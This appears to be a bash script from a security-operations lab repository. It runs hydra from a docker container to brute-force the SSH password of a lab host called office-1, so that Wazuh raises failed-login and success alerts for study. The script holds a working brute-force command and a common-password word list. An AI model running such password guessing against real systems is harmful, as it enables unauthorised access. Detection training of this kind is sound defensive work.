#!/bin/bash
# Author: Novi Sushmita
# Stage 01: the attacker guesses office-1's SSH password with a word list (hydra).
# Most guesses are wrong, so Wazuh sees a burst of failed logins; the last word is the real
# password, so it ends with a successful login. Run from the repo root:
#   bash stage-01-brute-force-ssh/attack.sh
set -e

docker exec soc-attacker sh -c '
cat > /tmp/passwords.txt <<WORDS
123456
password
123456789
12345678
qwerty
abc123
football
monkey
letmein
dragon
111111
baseball
iloveyou
master
sunshine
admin
welcome
login
princess
Password123
WORDS
echo "[*] guessing the SSH password of office-1 as user staff..."
hydra -l staff -P /tmp/passwords.txt -t 4 -I -f ssh://office-1
'
echo
echo "Done. Now open the dashboard and look at the alerts (see this stage README)."
